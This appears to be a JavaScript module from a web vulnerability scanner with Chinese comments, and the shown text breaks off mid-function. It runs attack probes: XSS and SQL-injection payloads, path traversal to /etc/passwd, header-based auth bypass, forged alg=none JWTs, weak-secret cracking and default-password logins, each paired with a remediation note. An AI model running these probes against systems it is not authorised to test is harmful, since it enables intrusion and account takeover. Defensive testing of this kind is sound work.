/**
 * 验证器（probe）
 *
 * 每个 check 都是"假设 → 对照实验 → 结论"，不靠特征字符串吹哨：
 *   - xss        反射点 + 上下文编码判定
 *   - sqli       布尔对照（真/假条件响应差异）+ 时间盲注（基线 vs 延时）
 *   - ssrf       本地回连 token 命中 / 回显内网内容
 *   - idor       两个身份交叉访问，比对状态码与正文相似度
 *   - authbypass 401/403 后的头部、路径、动词、编码绕过大全
 *   - jwt        alg=none、弱密钥爆破、kid 注入
 *   - traversal  路径穿越读文件特征
 *   - upload     上传 marker 并回读验证（破坏性，需 safeOnly=false）
 *   - openredirect 参数注入外域，看 Location
 *   - creds      默认/弱口令登录（破坏性，需 safeOnly=false）
 *   - headers    安全响应头、Cookie 标记、CORS 配置（防御向）
 *
 * 返回值统一为 Finding，可被 report.js 直接渲染成 md/json/sarif。
 */
import { fingerprint, normalizeUrl, nowIso, redact, safeJsonParse, sha256, truncate, unique } from './util.js'
import { mutatePayload, pathVariants, makeMarker, markerDigest } from './evade.js'
import { pickSecurityHeaders } from './recon.js'
import { detectWaf, testBypass } from './waf.js'
import { attachFromResponse } from './evidence.js'

export const SEVERITY = {
  critical: 'critical',
  high: 'high',
  medium: 'medium',
  low: 'low',
  info: 'info',
}

export const CONFIDENCE = { confirmed: 'confirmed', likely: 'likely', tentative: 'tentative' }

export function finding({ check, title, severity = 'medium', confidence = 'likely', target, parameter = '', payload = '', evidence = {}, remediation = '', refs = [], tags = [] }) {
  const id = fingerprint(check, target, parameter, payload)
  return {
    id,
    check,
    title,
    severity,
    confidence,
    target,
    parameter,
    payload: truncate(String(payload || ''), 300),
    evidence,
    remediation,
    refs,
    tags,
    at: nowIso(),
  }
}

// ── 小工具 ─────────────────────────────────────────────────────────────
export function withParam(url, param, value) {
  const u = normalizeUrl(url)
  if (!u) return String(url)
  u.searchParams.set(param, value)
  return u.href
}

export function getParam(url, param) {
  const u = normalizeUrl(url)
  return u ? u.searchParams.get(param) : null
}

function normalizeText(text = '') {
  return String(text)
    .replace(/<script[\s\S]*?<\/script>/gi, ' ')
    .replace(/<style[\s\S]*?<\/style>/gi, ' ')
    .replace(/<[^>]+>/g, ' ')
    .replace(/\s+/g, ' ')
    .trim()
    .toLowerCase()
}

/** 词集合 Jaccard 相似度：对"删掉一个字段"这种改动不敏感，对"换了整页"敏感。 */
export function similarity(a, b) {
  const ta = new Set(normalizeText(a).split(' ').filter(Boolean))
  const tb = new Set(normalizeText(b).split(' ').filter(Boolean))
  if (!ta.size && !tb.size) return 1
  let inter = 0
  for (const t of ta) if (tb.has(t)) inter += 1
  return inter / (ta.size + tb.size - inter)
}

function excerpt(text, needle, radius = 80) {
  const s = String(text || '')
  if (!needle) return truncate(s.replace(/\s+/g, ' '), 240)
  const idx = s.indexOf(needle)
  if (idx < 0) return truncate(s.replace(/\s+/g, ' '), 240)
  return s.slice(Math.max(0, idx - radius), Math.min(s.length, idx + needle.length + radius)).replace(/\s+/g, ' ')
}

function requireParam(url, param) {
  if (!param) throw new ProbeError('该检查需要 param 参数', 'PARAM_REQUIRED')
  return param
}

export class ProbeError extends Error {
  constructor(message, code = 'PROBE_ERROR', detail = {}) {
    super(message)
    this.name = 'ProbeError'
    this.code = code
    this.detail = detail
  }
}

// ── 具体检查 ───────────────────────────────────────────────────────────
export async function checkHeaders(ctx, { url }) {
  const res = await ctx.http.get(url)
  const h = res.headers
  const out = []
  const missing = []
  if (!h['strict-transport-security']) missing.push('strict-transport-security')
  if (!h['content-security-policy']) missing.push('content-security-policy')
  if (!h['x-content-type-options']) missing.push('x-content-type-options')
  if (!h['referrer-policy']) missing.push('referrer-policy')
  if (missing.length) {
    out.push(
      finding({
        check: 'headers',
        title: `缺少安全响应头：${missing.join(', ')}`,
        severity: 'low',
        confidence: 'confirmed',
        target: res.url,
        evidence: { status: res.status, headers: pickSecurityHeaders(h), missing },
        remediation: '在网关/应用层统一注入 HSTS、CSP、X-Content-Type-Options、Referrer-Policy。',
        refs: ['https://owasp.org/www-project-secure-headers/'],
        tags: ['defensive'],
      }),
    )
  }
  // CORS
  const acao = h['access-control-allow-origin']
  const acac = h['access-control-allow-credentials']
  if (acao === '*' && String(acac) === 'true') {
    out.push(
      finding({
        check: 'cors',
        title: 'CORS 同时允许任意来源与凭据',
        severity: 'high',
        confidence: 'confirmed',
        target: res.url,
        evidence: { acao, acac },
        remediation: '改为固定白名单来源，或放弃 credentials 模式。',
      }),
    )
  } else if (acao === '*') {
    out.push(
      finding({
        check: 'cors',
        title: 'CORS 允许任意来源（*）',
        severity: 'info',
        confidence: 'confirmed',
        target: res.url,
        evidence: { acao },
        remediation: '若接口返回敏感数据，改为来源白名单。',
      }),
    )
  }
  // Cookie 标记
  const cookies = []
  for (const c of [].concat(h['set-cookie'] || [])) {
    const flags = { raw: redact(String(c)), httpOnly: /httponly/i.test(c), secure: /secure/i.test(c), sameSite: (String(c).match(/samesite=([\w-]+)/i) || [])[1] || '' }
    if (!flags.httpOnly || !flags.secure) cookies.push(flags)
  }
  if (cookies.length) {
    out.push(
      finding({
        check: 'cookie-flags',
        title: 'Cookie 缺少 HttpOnly/Secure 标记',
        severity: 'medium',
        confidence: 'confirmed',
        target: res.url,
        evidence: { cookies },
        remediation: '会话 Cookie 至少加 HttpOnly + Secure + SameSite=Lax。',
      }),
    )
  }
  return { check: 'headers', url: res.url, findings: out, observed: { status: res.status, headers: pickSecurityHeaders(h) } }
}

const XSS_PAYLOADS = [
  '<peel>"><script>alert(1)</script>',
  "'><img src=x onerror=alert(1)>",
  'javascript:alert(1)',
]

export async function checkXss(ctx, { url, param, payloads = XSS_PAYLOADS }) {
  requireParam(url, param)
  const out = []
  for (const payload of payloads) {
    for (const variant of mutatePayload(payload, ctx.cfg.evade?.enabled === false ? [] : ctx.cfg.evade?.encodings || [])) {
      const target = withParam(url, param, variant.text)
      let res
      try {
        res = await ctx.http.get(target)
      } catch (error) {
        if (error.code === 'SCOPE_DENIED') throw error
        continue
      }
      const body = res.text || ''
      const reflected = body.includes(variant.text)
      const dangerous = reflected && /<script|onerror=|onload=/i.test(variant.text)
      if (dangerous) {
        const context = /<script[^>]*>[^<]*$/i.test(body.slice(0, body.indexOf(variant.text))) ? 'script' : '<script> 可执行上下文'
        out.push(
          attachFromResponse(
            finding({
              check: 'xss',
              title: '反射型 XSS（载荷原样回显且未编码）',
              severity: 'high',
              confidence: 'confirmed',
              target: res.url,
              parameter: param,
              payload: variant.text,
              evidence: { encoding: variant.label, status: res.status, context, excerpt: excerpt(body, variant.text) },
              remediation: '按输出上下文做 HTML/属性/JS 编码；优先使用自动转义模板与 CSP。',
              refs: ['https://owasp.org/www-community/attacks/xss/'],
            }),
            { url: res.url, res },
          ),
        )
        return { check: 'xss', url: res.url, findings: out }
      }
      if (reflected) {
        out.push(
          finding({
            check: 'xss',
            title: '参数原样回显（潜在 XSS 上下文）',
            severity: 'medium',
            confidence: 'tentative',
            target: res.url,
            parameter: param,
            payload: variant.text,
            evidence: { encoding: variant.label, excerpt: excerpt(body, variant.text) },
            remediation: '确认输出上下文后做对应编码。',
          }),
        )
        return { check: 'xss', url: res.url, findings: out }
      }
    }
  }
  return { check: 'xss', url, findings: out, observed: { tested: payloads.length * Math.max(1, (ctx.cfg.evade?.encodings || []).length) } }
}

export async function checkSqli(ctx, { url, param, delaySeconds }) {
  requireParam(url, param)
  const out = []
  const truthy = `${getParam(url, param) ?? '1'}' AND '1'='1`
  const falsy = `${getParam(url, param) ?? '1'}' AND '1'='2`
  const baseRes = await ctx.http.get(url)
  const trueRes = await ctx.http.get(withParam(url, param, truthy))
  const falseRes = await ctx.http.get(withParam(url, param, falsy))

  const simTrue = similarity(baseRes.text, trueRes.text)
  const simFalse = similarity(baseRes.text, falseRes.text)
  const statusDiff = trueRes.status !== falseRes.status
  const booleanSignal = simTrue - simFalse > 0.25 || (statusDiff && Math.abs(simTrue - simFalse) > 0.1)

  if (booleanSignal) {
    out.push(
      attachFromResponse(
        finding({
          check: 'sqli',
          title: '布尔型 SQL 注入（真假条件响应可区分）',
          severity: 'high',
          confidence: 'likely',
          target: baseRes.url,
          parameter: param,
          payload: `${truthy} | ${falsy}`,
          evidence: {
            similarity: { baseline_vs_true: Number(simTrue.toFixed(3)), baseline_vs_false: Number(simFalse.toFixed(3)) },
            status: { baseline: baseRes.status, true: trueRes.status, false: falseRes.status },
          },
          remediation: '参数化查询/预编译语句；对输入做类型与白名单校验。',
          refs: ['https://owasp.org/www-community/attacks/SQL_Injection'],
        }),
        { url: trueRes.url, res: trueRes },
      ),
    )
  }

  // 时间盲注
  const delay = Number(delaySeconds ?? ctx.cfg.probe.delaySeconds ?? 5)
  const timePayload = `${getParam(url, param) ?? '1'}' AND SLEEP(${delay})-- -`
  const t0 = Date.now()
  let timeRes
  try {
    timeRes = await ctx.http.get(withParam(url, param, timePayload), { timeoutMs: (delay + 10) * 1000 })
  } catch (error) {
    timeRes = { status: 0, elapsedMs: Date.now() - t0, text: '', error: error.message }
  }
  const elapsed = timeRes.elapsedMs ?? Date.now() - t0
  const baselineElapsed = baseRes.elapsedMs || 0
  if (elapsed - baselineElapsed >= delay * 800) {
    out.push(
      finding({
        check: 'sqli',
        title: '时间盲注（注入 SLEEP 后响应显著延迟）',
        severity: 'high',
        confidence: 'likely',
        target: baseRes.url,
        parameter: param,
        payload: timePayload,
        evidence: { baselineMs: baselineElapsed, injectedMs: elapsed, delaySeconds: delay },
        remediation: '参数化查询；数据库账号最小权限；查询超时与限流。',
      }),
    )
  }
  return {
    check: 'sqli',
    url: baseRes.url,
    findings: out,
    observed: { simTrue: Number(simTrue.toFixed(3)), simFalse: Number(simFalse.toFixed(3)), elapsed, baselineElapsed },
  }
}

export async function checkSsrf(ctx, { url, param }) {
  requireParam(url, param)
  const out = []
  const oast = ctx.oast
  if (!oast || oast.available === false) {
    return { check: 'ssrf', url, findings: out, observed: { note: 'oast 不可用，仅做回显检测' } }
  }
  const token = oast.newToken('ssrf')
  const candidates = [
    { label: 'oast', value: token.url },
    { label: 'loopback', value: `http://127.0.0.1:${oast.port || 80}/` },
  ]
  const results = []
  for (const c of candidates) {
    let res
    try {
      res = await ctx.http.get(withParam(url, param, c.value), { redirect: false })
    } catch (error) {
      results.push({ label: c.label, error: error.message })
      continue
    }
    const echoed = /169\.254\.169\.254|127\.0\.0\.1|root:x:0:0/i.test(res.text || '')
    results.push({ label: c.label, status: res.status, length: res.length, echoed })
    if (echoed) {
      out.push(
        finding({
          check: 'ssrf',
          title: 'SSRF：服务端取回内网地址内容并回显',
          severity: 'critical',
          confidence: 'confirmed',
          target: res.url,
          parameter: param,
          payload: c.value,
          evidence: { label: c.label, status: res.status, excerpt: excerpt(res.text, 'root:x:0:0') },
          remediation: '出站白名单 + 解析后校验 IP + 禁用非 http(s) 协议 + 元数据地址封禁。',
        }),
      )
    }
  }
  const hit = await oast.waitFor(token.token, 5000)
  if (hit) {
    out.push(
      finding({
        check: 'ssrf',
        title: 'SSRF：目标主动回连带外地址',
        severity: 'critical',
        confidence: 'confirmed',
        target: url,
        parameter: param,
        payload: token.url,
        evidence: { oast: token.token, hits: oast.hitCount(token.token) },
        remediation: '限制出站目标；对用户可控 URL 做解析后校验与重定向二次校验。',
      }),
    )
  }
  return { check: 'ssrf', url, findings: out, observed: { candidates: results, oastHits: oast.hitCount(token.token) } }
}

export async function checkIdor(ctx, { url, param, identities }) {
  requireParam(url, param)
  const ids = identities || ctx.cfg.probe.identities || {}
  const a = ids.a || {}
  const b = ids.b || {}
  const build = (identity) => ({
    headers: { ...(identity.headers || {}) },
    ...(identity.cookies ? { headers: { ...(identity.headers || {}), Cookie: identity.cookies } } : {}),
  })
  if (!a.cookies && !Object.keys(a.headers || {}).length) {
    throw new ProbeError('ido r 需要 identities.a（Cookie 或 Authorization 头）', 'IDENTITY_REQUIRED')
  }
  const out = []
  const resA = await ctx.http.get(url, build(a))
  const resB = await ctx.http.get(url, build(b))
  const sameBody = similarity(resA.text, resB.text) > 0.95
  const bothOk = resA.status >= 200 && resA.status < 300 && resB.status >= 200 && resB.status < 300
  if (bothOk && sameBody && resA.length > 32) {
    out.push(
      finding({
        check: 'idor',
        title: '水平越权嫌疑：两个身份返回完全相同的资源正文',
        severity: 'high',
        confidence: 'likely',
        target: resA.url,
        parameter: param,
        evidence: {
          statusA: resA.status,
          statusB: resB.status,
          lengthA: resA.length,
          lengthB: resB.length,
          similarity: Number(similarity(resA.text, resB.text).toFixed(3)),
        },
        remediation: '服务端按会话主体校验对象归属（对象级授权），不要信任客户端传入的 id。',
        refs: ['https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/'],
      }),
    )
  } else if (bothOk && !sameBody) {
    out.push(
      finding({
        check: 'idor',
        title: '两身份均可访问同一资源（内容不同，需人工确认归属）',
        severity: 'medium',
        confidence: 'tentative',
        target: resA.url,
        parameter: param,
        evidence: { statusA: resA.status, statusB: resB.status, similarity: Number(similarity(resA.text, resB.text).toFixed(3)) },
        remediation: '核对接口是否按 owner 过滤；补充对象级授权测试。',
      }),
    )
  }
  return {
    check: 'idor',
    url: resA.url,
    findings: out,
    observed: { a: { status: resA.status, length: resA.length }, b: { status: resB.status, length: resB.length }, similarity: Number(similarity(resA.text, resB.text).toFixed(3)) },
  }
}

const BYPASS_HEADERS = [
  { label: 'X-Forwarded-For', headers: { 'X-Forwarded-For': '127.0.0.1' } },
  { label: 'X-Real-IP', headers: { 'X-Real-IP': '127.0.0.1' } },
  { label: 'X-Originating-IP', headers: { 'X-Originating-IP': '127.0.0.1' } },
  { label: 'X-Forwarded-Host', headers: { 'X-Forwarded-Host': 'localhost' } },
  { label: 'X-Original-URL', headers: { 'X-Original-URL': '/' } },
  { label: 'X-Rewrite-URL', headers: { 'X-Rewrite-URL': '/' } },
  { label: 'X-Custom-IP-Authorization', headers: { 'X-Custom-IP-Authorization': '127.0.0.1' } },
  { label: 'X-HTTP-Method-Override', headers: { 'X-HTTP-Method-Override': 'GET' } },
  { label: 'Referer-internal', headers: { Referer: 'http://127.0.0.1/' } },
  { label: 'X-Forwarded-Prefix', headers: { 'X-Forwarded-Prefix': '/' } },
]

export async function checkAuthBypass(ctx, { url, headers = {} }) {
  const out = []
  const base = await ctx.http.get(url, { headers, redirect: false })
  const baseline = { status: base.status, length: base.length }
  const blocked = [401, 403].includes(base.status)
  const attempts = []

  const record = async (label, target, extra = {}) => {
    let res
    try {
      res = await ctx.http.get(target, { headers: { ...headers, ...(extra.headers || {}) }, redirect: false, method: extra.method || 'GET' })
    } catch (error) {
      attempts.push({ label, error: error.message })
      return null
    }
    const entry = {
      label,
      url: target,
      status: res.status,
      length: res.length,
      similarity: Number(similarity(base.text, res.text).toFixed(3)),
    }
    attempts.push(entry)
    if (blocked && res.status !== base.status && res.status < 400) {
      out.push(
        finding({
          check: 'authbypass',
          title: `访问控制绕过：${label} 使 ${base.status} → ${res.status}`,
          severity: res.status < 300 ? 'critical' : 'high',
          confidence: 'likely',
          target: res.url,
          evidence: { baseline, bypass: entry, technique: label },
          remediation: '在网关层统一鉴权，不带条件信任 X-Forwarded-*；路径规范化后再做匹配；对方法覆盖头做白名单。',
        }),
      )
    }
    return res
  }

  for (const h of BYPASS_HEADERS) await record(h.label, url, { headers: h.headers })

  // 路径变形
  const u = normalizeUrl(url)
  if (u) {
    for (const v of pathVariants(u.pathname)) {
      if (v.label === 'raw') continue
      const target = `${u.origin}${v.text}${u.search}`
      await record(`path:${v.label}`, target)
    }
    // 大小写与扩展名
    await record('path:trailing-dot', `${u.origin}${u.pathname.replace(/\/?$/, '/')}.`)
    await record('path:double-extension', `${u.origin}${u.pathname}.json`)
  }
  return {
    check: 'authbypass',
    url,
    findings: out,
    observed: { baseline, blocked, attempts: attempts.slice(0, 40) },
  }
}

// ── JWT ────────────────────────────────────────────────────────────────
export function decodeJwt(token) {
  const parts = String(token).split('.')
  if (parts.length < 2) return null
  const dec = (s) => {
    try {
      return JSON.parse(Buffer.from(s.replace(/-/g, '+').replace(/_/g, '/'), 'base64').toString('utf8'))
    } catch {
      return null
    }
  }
  return { header: dec(parts[0]), payload: dec(parts[1]), signature: parts[2] || '', raw: token }
}

function b64url(input) {
  return Buffer.from(input).toString('base64').replace(/=/g, '').replace(/\+/g, '-').replace(/\//g, '_')
}

export function forgeJwtNone(token) {
  const d = decodeJwt(token)
  if (!d) return null
  const header = { ...d.header, alg: 'none' }
  return `${b64url(JSON.stringify(header))}.${b64url(JSON.stringify(d.payload))}.`
}

export function forgeJwtKid(token, kid = '../../../../etc/passwd') {
  const d = decodeJwt(token)
  if (!d) return null
  const header = { ...d.header, kid }
  return `${b64url(JSON.stringify(header))}.${b64url(JSON.stringify(d.payload))}.${d.signature}`
}

const WEAK_SECRETS = ['secret', 'changeme', 'jwt', 'password', '123456', 'test', 'key', 'admin', 'peel']

/** HS256 弱口令爆破（本地计算，不发请求）。 */
export async function crackJwtSecret(token, wordlist = WEAK_SECRETS) {
  const d = decodeJwt(token)
  if (!d || !/HS(256|384|512)/i.test(d.header?.alg || '')) return { found: false, reason: 'not-hmac' }
  const { createHmac } = await import('node:crypto')
  const [h, p] = token.split('.')
  const alg = String(d.header.alg).toUpperCase()
  for (const secret of wordlist) {
    const sig = createHmac(alg.replace('HS', 'sha'), secret).update(`${h}.${p}`).digest('base64').replace(/=/g, '').replace(/\+/g, '-').replace(/\//g, '_')
    if (sig === d.signature) return { found: true, secret, algorithm: alg }
  }
  return { found: false, tested: wordlist.length }
}

export async function checkJwt(ctx, { token, url }) {
  const out = []
  const d = decodeJwt(token)
  if (!d) throw new ProbeError('不是合法 JWT', 'BAD_JWT')
  const header = d.header || {}
  if (/none$/i.test(String(header.alg || ''))) {
    out.push(
      finding({
        check: 'jwt',
        title: 'alg=none 已被服务端接受（未验证签名）',
        severity: 'critical',
        confidence: 'confirmed',
        target: url || 'jwt',
        evidence: { header },
        remediation: '服务端固定允许的算法集合，拒绝 none；使用库的 verify 而非 decode。',
      }),
    )
  }
  const crack = await crackJwtSecret(token, ctx.cfg.probe.jwtSecrets || WEAK_SECRETS)
  if (crack.found) {
    out.push(
      finding({
        check: 'jwt',
        title: `JWT 使用弱密钥（${crack.secret}）`,
        severity: 'critical',
        confidence: 'confirmed',
        target: url || 'jwt',
        evidence: { algorithm: crack.algorithm, secretLength: crack.secret.length },
        remediation: '换用 >=256bit 随机密钥并轮换；密钥放 KMS，不进代码库。',
      }),
    )
  }
  if (!url) {
    return { check: 'jwt', url: '', findings: out, observed: { header, claims: d.payload, crack } }
  }
  const forged = forgeJwtNone(token)
  let res = null
  try {
    res = await ctx.http.get(url, { headers: { Authorization: `Bearer ${forged}` } })
  } catch (error) {
    res = { status: 0, length: 0, error: error.message }
  }
  if (res.status && res.status < 400) {
    out.push(
      finding({
        check: 'jwt',
        title: '伪造 alg=none token 被接受',
        severity: 'critical',
        confidence: 'confirmed',
        target: url,
        evidence: { forged: truncate(forged, 120), status: res.status },
        remediation: '强制校验签名与白名单算法。',
      }),
    )
  }
  return {
    check: 'jwt',
    url,
    findings: out,
    observed: { header, claims: Object.keys(d.payload || {}), crack, forgedStatus: res.status },
  }
}

// ── 路径穿越 ───────────────────────────────────────────────────────────
const TRAVERSAL_PAYLOADS = [
  '../../../../../../etc/passwd',
  '..\\..\\..\\..\\windows\\win.ini',
  '....//....//....//etc/passwd',
  '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
  '/etc/passwd%00.png',
]

export async function checkTraversal(ctx, { url, param }) {
  requireParam(url, param)
  const out = []
  const tested = []
  for (const payload of TRAVERSAL_PAYLOADS) {
    let res
    try {
      res = await ctx.http.get(withParam(url, param, payload))
    } catch (error) {
      if (error.code === 'SCOPE_DENIED') throw error
      tested.push({ payload, error: error.message })
      continue
    }
    const body = res.text || ''
    const unix = /root:[x*]?:0:0:/.test(body)
    const win = /\[fonts\]|for 16-bit app support/i.test(body)
    tested.push({ payload, status: res.status, length: res.length, unix, win })
    if (unix || win) {
      out.push(
        attachFromResponse(
          finding({
            check: 'traversal',
            title: '路径穿越：读取到系统文件',
            severity: 'critical',
            confidence: 'confirmed',
            target: res.url,
            parameter: param,
            payload,
            evidence: { status: res.status, excerpt: excerpt(body, unix ? 'root:' : '[fonts]') },
            remediation: '用 ID/白名单映射文件，不做路径拼接；规范化后校验前缀；禁用同目录符号链接。',
          }),
          { url: res.url, res },
        ),
      )
      break
    }
  }
  return { check: 'traversal', url, findings: out, observed: { tested } }
}

// ── 文件上传 ───────────────────────────────────────────────────────────
/**
 * 破坏性检查：需要 safeOnly=false。
 * 只上传带唯一 marker 的无害文件（不是 webshell），靠回读 marker 判断"上传即可执行"。
 */
export async function checkUpload(ctx, { url, field = 'file', verifyUrl = '', filename = 'peel-check.txt', form = {} }) {
  if (ctx.cfg.probe.safeOnly !== false) {
    throw new ProbeError('文件上传检查属破坏性动作，需先设 probe.safeOnly=false', 'SAFE_ONLY')
  }
  const marker = makeMarker('upload')
  const boundary = `----peel${Date.now().toString(16)}`
  const parts = []
  for (const [k, v] of Object.entries(form)) {
    parts.push(`--${boundary}\r\nContent-Disposition: form-data; name="${k}"\r\n\r\n${v}\r\n`)
  }
  const body = Buffer.concat([
    Buffer.from(parts.join('')),
    Buffer.from(`--${boundary}\r\nContent-Disposition: form-data; name="${field}"; filename="${filename}"\r\nContent-Type: text/plain\r\n\r\n${marker}\r\n`),
    Buffer.from(`--${boundary}--\r\n`),
  ])
  const res = await ctx.http.post(url, body, {
    headers: { 'Content-Type': `multipart/form-data; boundary=${boundary}`, 'Content-Length': body.length },
  })
  const out = []
  const accepted = res.status < 400
  const uploadPath = verifyUrl || (res.text && (res.text.match(/(\/[\w./-]*\.(?:txt|php|jsp|aspx))/i) || [])[1]) || ''
  let readback = null
  if (accepted && uploadPath) {
    try {
      readback = await ctx.http.get(normalizeUrl(uploadPath, res.url)?.href || uploadPath)
    } catch (error) {
      readback = { error: error.message }
    }
    if (readback && String(readback.text || '').includes(marker)) {
      out.push(
        finding({
          check: 'upload',
          title: '上传文件可匿名回读（未授权访问）',
          severity: 'high',
          confidence: 'confirmed',
          target: res.url,
          evidence: { marker: markerDigest(marker), path: uploadPath, status: readback.status },
          remediation: '上传目录禁止执行与直读；文件名随机化；通过鉴权下载接口分发。',
        }),
      )
    }
  }
  return {
    check: 'upload',
    url,
    findings: out,
    observed: { status: res.status, accepted, uploadPath, marker: markerDigest(marker), readbackStatus: readback?.status ?? null },
  }
}

// ── 开放重定向 ─────────────────────────────────────────────────────────
const REDIRECT_PAYLOADS = ['https://evil.peel.test/', '//evil.peel.test/', '/\\evil.peel.test/', 'https:evil.peel.test']

export async function checkOpenRedirect(ctx, { url, param }) {
  requireParam(url, param)
  const out = []
  for (const payload of REDIRECT_PAYLOADS) {
    let res
    try {
      res = await ctx.http.get(withParam(url, param, payload), { redirect: false })
    } catch (error) {
      if (error.code === 'SCOPE_DENIED') throw error
      continue
    }
    const loc = String(res.headers.location || '')
    if (/evil\.peel\.test/i.test(loc) && res.status >= 300 && res.status < 400) {
      out.push(
        finding({
          check: 'openredirect',
          title: '开放重定向（跳转到外部域）',
          severity: 'medium',
          confidence: 'confirmed',
          target: res.url,
          parameter: param,
          payload,
          evidence: { status: res.status, location: loc },
          remediation: '只允许相对路径或严格白名单域名；跳转前校验 scheme 与 host。',
        }),
      )
      break
    }
  }
  return { check: 'openredirect', url, findings: out }
}

// ── GraphQL 内省 ────────────────────────────────────────────────────────
const GRAPHQL_INTROSPECTION = '{ __schema { queryType { name } types { name kind } } }'

export async function checkGraphql(ctx, { url }) {
  if (!url) throw new ProbeError('该检查需要 url', 'URL_REQUIRED')
  const out = []
  let res
  try {
    res = await ctx.http.post(url, { query: GRAPHQL_INTROSPECTION }, { json: true, redirect: false })
  } catch (error) {
    if (error.code === 'SCOPE_DENIED') throw error
    return { check: 'graphql', url, findings: out, observed: { error: error.message } }
  }
  const body = safeJsonParse(res.text, null)
  const schema = body?.data?.__schema
  const types = Array.isArray(schema?.types) ? schema.types : []
  const errors = Array.isArray(body?.errors) ? body.errors.map((e) => e?.message || String(e)) : []
  if (schema) {
    out.push(
      finding({
        check: 'graphql',
        title: 'GraphQL 内省开启：schema 可被未授权读取',
        severity: 'low',
        confidence: 'confirmed',
        target: res.url,
        evidence: {
          status: res.status,
          queryType: schema.queryType?.name || '',
          typeCount: types.length,
          sampleTypes: types.slice(0, 10).map((t) => t?.name).filter(Boolean),
        },
        remediation: '生产环境关闭 introspection；对 query/mutation 做字段级鉴权；限制错误回显。',
        refs: ['https://graphql.org/learn/introspection/'],
        tags: ['info-disclosure'],
      }),
    )
  }
  return {
    check: 'graphql',
    url: res.url,
    findings: out,
    observed: { status: res.status, errors, typeCount: types.length },
  }
}

// ── 弱口令 ─────────────────────────────────────────────────────────────
export async function checkCreds(ctx, { url, userField = 'username', passField = 'password', creds = [], successRe = '' }) {
  if (ctx.cfg.probe.safeOnly !== false) {
    throw new ProbeError('弱口令尝试需先设 probe.safeOnly=false', 'SAFE_ONLY')
  }
  const list = creds.length ? creds : [['admin', 'admin'], ['admin', '123456'], ['test', 'test']]
  const out = []
  const tried = []
  for (const [user, pass] of list) {
    const body = new URLSearchParams({ [userField]: user, [passField]: pass }).toString()
    let res
    try {
      res = await ctx.http.post(url, body, { headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, redirect: false })
    } catch (error) {
      tried.push({ user, error: error.message })
      continue
    }
    const ok = successRe ? new RegExp(successRe, 'i').test(res.text || '') : res.status >= 300 && res.status < 400
    tried.push({ user, status: res.status, ok })
    if (ok) {
      out.push(
        finding({
          check: 'creds',
          title: `弱口令可用：${user}`,
          severity: 'critical',
          confidence: 'confirmed',
          target: url,
          evidence: { status: res.status, location: res.headers.location || '', user },
          remediation: '强制 MFA、密码策略与登录限速；检测撞库与异常地理位置。',
        }),
      )
      break
    }
  }
  return { check: 'creds', url, findings: out, observed: { tried } }
}

// ── WAF ────────────────────────────────────────────────────────────────
export async function checkWaf(ctx, { url } = {}) {
  const result = await detectWaf({ http: ctx.http, url })
  const findings = []
  if (result.ok && result.waf) {
    findings.push(
      finding({
        check: 'waf',
        title: `前置 WAF：${result.waf.name}`,
        severity: 'info',
        confidence: result.waf.id === 'generic' ? 'likely' : 'confirmed',
        target: result.url,
        evidence: { waf: result.waf.id, evidence: result.waf.evidence, blocked: `${result.blocked}/${result.total}`, bypass: result.waf.bypass },
        remediation: '确认拦截规则与放行策略；评估是否需要源站直连或白名单。',
        tags: ['waf'],
      }),
    )
  }
  return { check: 'waf', url: result.url, findings, observed: { verdict: result.verdict, blocked: result.blocked, total: result.total, probes: result.probes.slice(0, 6) } }
}

export async function checkWafBypass(ctx, { url, param = 'q', payload = '<script>alert(1)</script>' } = {}) {
  const wafRes = await detectWaf({ http: ctx.http, url })
  const res = await testBypass({ http: ctx.http, url, param, payload, waf: wafRes.waf })
  const findings = []
  if (res.ok) {
    findings.push(
      finding({
        check: 'waf-bypass',
        title: `WAF 绕过：${res.passed} 个变体未被拦截`,
        severity: 'medium',
        confidence: 'likely',
        target: res.url,
        parameter: param,
        payload: res.winners[0]?.text || '',
        evidence: {
          waf: res.waf,
          rawBlocked: res.raw.blocked,
          winners: res.winners.slice(0, 5).map((w) => ({ label: w.label, status: w.status })),
        },
        remediation: '补齐编码/规范化层规则；对参数做解码后再匹配；源站不要裸奔。',
        tags: ['waf'],
      }),
    )
  }
  return { check: 'waf-bypass', url: res.url, findings, observed: { waf: res.waf, raw: res.raw, tested: res.tested, passed: res.passed, winners: res.winners.slice(0, 5) } }
}

// ── 注册表 ─────────────────────────────────────────────────────────────
export const CHECKS = {
  headers: { fn: checkHeaders, needsParam: false, destructive: false, desc: '安全响应头 / Cookie / CORS' },
  xss: { fn: checkXss, needsParam: true, destructive: false, desc: '反射型 XSS' },
  sqli: { fn: checkSqli, needsParam: true, destructive: false, desc: '布尔 + 时间盲注' },
  ssrf: { fn: checkSsrf, needsParam: true, destructive: false, desc: '带外回连 / 内网回显' },
  idor: { fn: checkIdor, needsParam: true, destructive: false, desc: '水平越权' },
  authbypass: { fn: checkAuthBypass, needsParam: false, destructive: false, desc: '访问控制绕过矩阵' },
  jwt: { fn: checkJwt, needsParam: false, destructive: false, desc: 'JWT alg=none / 弱密钥' },
  traversal: { fn: checkTraversal, needsParam: true, destructive: false, desc: '路径穿越' },
  upload: { fn: checkUpload, needsParam: false, destructive: true, desc: '上传与回读（破坏性）' },
  openredirect: { fn: checkOpenRedirect, needsParam: true, destructive: false, desc: '开放重定向' },
  graphql: { fn: checkGraphql, needsParam: false, destructive: false, desc: 'GraphQL 内省暴露' },
  waf: { fn: checkWaf, needsParam: false, destructive: false, desc: 'WAF 指纹' },
  'waf-bypass': { fn: checkWafBypass, needsParam: true, destructive: false, desc: 'WAF 编码绕过' },
  creds: { fn: checkCreds, needsParam: false, destructive: true, desc: '弱口令（破坏性）' },
}

export async function runCheck(name, ctx, args = {}) {
  const entry = CHECKS[name]
  if (!entry) throw new ProbeError(`未知检查 ${name}，可选：${Object.keys(CHECKS).join(', ')}`, 'UNKNOWN_CHECK')
  const started = Date.now()
  try {
    const result = await entry.fn(ctx, args)
    return { ok: true, elapsedMs: Date.now() - started, ...result }
  } catch (error) {
    return {
      ok: false,
      check: name,
      elapsedMs: Date.now() - started,
      error: error.message,
      code: error.code || 'PROBE_ERROR',
      findings: [],
    }
  }
}

/** 批量：自动补默认 headers 检查，其余按需。 */
export async function runSuite(names, ctx, argsByCheck = {}) {
  const results = []
  for (const name of names) {
    const result = await runCheck(name, ctx, { url: argsByCheck.url, ...(argsByCheck[name] || argsByCheck) })
    results.push(result)
    if (ctx.ledger) {
